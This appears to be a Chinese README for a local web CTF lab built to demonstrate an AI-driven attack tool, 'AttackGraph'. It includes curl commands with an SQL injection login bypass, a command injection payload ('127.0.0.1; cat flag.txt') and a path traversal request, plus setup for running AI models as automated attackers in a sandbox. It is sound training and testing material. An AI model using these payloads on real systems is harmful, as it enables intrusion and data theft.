# Web CTF 演示靶场

本地、无外部依赖的 Web CTF 靶场，用于演示 AttackGraph 从侦察、认证绕过、命令注入到路径穿越的完整攻击图流程。

> 仅用于本机授权测试。不要将 `CTF_BIND=0.0.0.0` 的实例暴露到不可信网络。

## 靶场入口

| 路径 | 说明 |
| --- | --- |
| `GET /robots.txt` | 暴露 `/admin` 和 `/download` |
| `POST /login` | 模拟 SQL 注入绕过，成功后写入 `lab_session` Cookie 并跳转后台 |
| `GET /admin` | 需要会话；展示后台和诊断入口 |
| `POST /admin/ping` | 模拟命令注入；`host=127.0.0.1; cat flag.txt` 返回 flag |
| `GET /download?name=../flag.txt` | 模拟路径穿越，返回 flag |

默认 flag：`POCTF{l4b_acceptance}`，可通过 `CTF_FLAG` 覆盖。

## 仅启动靶场

```bash
npm run lab:web-ctf
```

默认监听 `127.0.0.1:8080`，适合本地手工验证：

```bash
curl -i http://127.0.0.1:8080/robots.txt
curl -i -c cookies.txt -d "username=admin' OR '1'='1' -- &password=x" http://127.0.0.1:8080/login
curl -i -b cookies.txt -d "host=127.0.0.1; cat flag.txt" http://127.0.0.1:8080/admin/ping
curl -i -b cookies.txt "http://127.0.0.1:8080/download?name=../flag.txt"
```

## 演示完整 AttackGraph 流程

前置条件：

1. 已完成 AttackGraph bootstrap，`%APPDATA%\attackgraph\config.yaml`（或 `~/.config/attackgraph/`）中有模型配置；
2. 已配置可用沙箱镜像；
3. `attackgraph` 已在 PATH 中，或通过 `ATTACKGRAPH_BIN` 指定。

```bash
npm run demo:web-ctf -- --model deepseek/deepseek-flash
```

脚本会：

1. 在随机端口启动靶场；
2. 自动验证 robots、SQLi 登录、命令注入、路径穿越；
3. 以 `host.docker.internal:<port>` 为目标创建任务，并注入 `host.docker.internal:host-gateway`，让沙箱容器访问宿主靶场；
4. 轮询任务状态，结束后打印运行目录、工作台链接和 `task_summary.md`。

常用参数：

```bash
# 指定模型（必须与全局配置的 provider 前缀一致）
npm run demo:web-ctf -- --model openai/gpt-4.1

# 指定沙箱镜像（不指定则沿用全局配置）
npm run demo:web-ctf -- --model deepseek/deepseek-flash --image gammer0/attackgraph-toolset:latest

# 只创建任务，不等待结束；靶场保持运行，Ctrl+C 退出
npm run demo:web-ctf -- --no-wait

# 只启动靶场并验证漏洞，不创建任务（适合 CI 或手工调试）
npm run demo:web-ctf -- --smoke-only

# 任务结束后保持靶场与服务运行，便于手工检查工作台
npm run demo:web-ctf -- --keep-alive
```

如果 AttackGraph 服务未运行，脚本会尝试执行 `attackgraph --no-open`；已有服务则直接复用。可通过 `--no-start-server` 禁止自动启动。
